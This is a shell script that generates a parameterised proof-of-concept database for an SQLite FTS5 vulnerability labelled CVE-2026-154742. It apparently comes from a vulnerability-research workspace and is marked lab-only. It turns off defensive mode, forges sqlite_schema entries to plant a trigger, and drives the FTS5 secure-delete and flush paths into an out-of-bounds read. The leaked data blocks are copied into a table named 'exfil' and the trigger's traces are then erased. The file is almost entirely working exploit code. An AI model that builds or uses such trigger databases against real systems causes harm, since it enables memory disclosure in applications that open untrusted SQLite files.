#!/bin/sh
# build_variant.sh <out.db> <n_x> [n_src]  -- parameterised CVE-2026-154742 trigger DB.
# Same recipe as agents/fts5-154742/pocs/build_trig154742.sh, with:
#   n_x   = number of 'x' tokens in the long re-inserted text (253 in the forum PoC;
#           the last 'aa' token then sits at position n_x+1 -> the flush reads a
#           "size" varint = n_x+3 -> nPos = (n_x+3)/2 -> nCopy = varintlen + nPos)
#   n_src = number of rows in table src -> number of trigger firings (default 1)
# Lab only (no device).  Uses sqlite3_353_pg (DBPAGE) to forge sqlite_schema.
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
OUT=${1:?out.db}
NX=${2:-253}
NS=${3:-1}
SQLITE=${SQLITE355:-/tmp/leak154742-steer/sqlite3_cli}
[ -x "$SQLITE" ] || SQLITE=/tmp/fts5-154742/bin/sqlite3_355
rm -f "$OUT"
{
  cat <<'SQL'
.dbconfig defensive off
CREATE TABLE a_dr(i INTEGER PRIMARY KEY, lo);
INSERT INTO a_dr VALUES(1,'zz'),(2,'a');
CREATE TABLE exfil(id INTEGER, block BLOB);
CREATE TABLE src(x);
SQL
  i=1
  while [ "$i" -le "$NS" ]; do echo "INSERT INTO src VALUES($i);"; i=$((i+1)); done
  cat <<'SQL'
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','vcreate','v',0,'CREATE VIRTUAL TABLE v USING fts5(body, content='''')');
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','vvcreate','vv',0,'CREATE VIRTUAL TABLE vv USING fts5vocab(v, instance)');
SQL
  printf "%s\n" "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','tr','src',0,'CREATE TRIGGER tr AFTER INSERT ON src BEGIN INSERT INTO v(v, rank) VALUES(''secure-delete'', 1); INSERT INTO v(rowid, body) VALUES(3,''aa''),(4,''zz''); INSERT INTO v(rowid, body, v) SELECT CASE WHEN a_dr.i=1 THEN 2 ELSE 3 END, CASE WHEN a_dr.i=1 THEN ''a0 aa'' WHEN vv.term=''a0'' THEN ''aa'' ELSE ''aa '' || replace(hex(zeroblob($NX)),''00'',''x '') || ''aa'' END, CASE WHEN a_dr.i=2 AND vv.term=''a0'' THEN ''delete'' END FROM a_dr CROSS JOIN vv WHERE vv.term>=a_dr.lo LIMIT 3; INSERT INTO v(v) VALUES(''flush''); INSERT INTO exfil SELECT id, block FROM v_data; DELETE FROM sqlite_schema WHERE name IN (''v_data'',''v_idx'',''v_docsize'',''v_config''); END');"
  echo "PRAGMA writable_schema=RESET;"
} | "$SQLITE" "$OUT" >/dev/null
ls -l "$OUT"
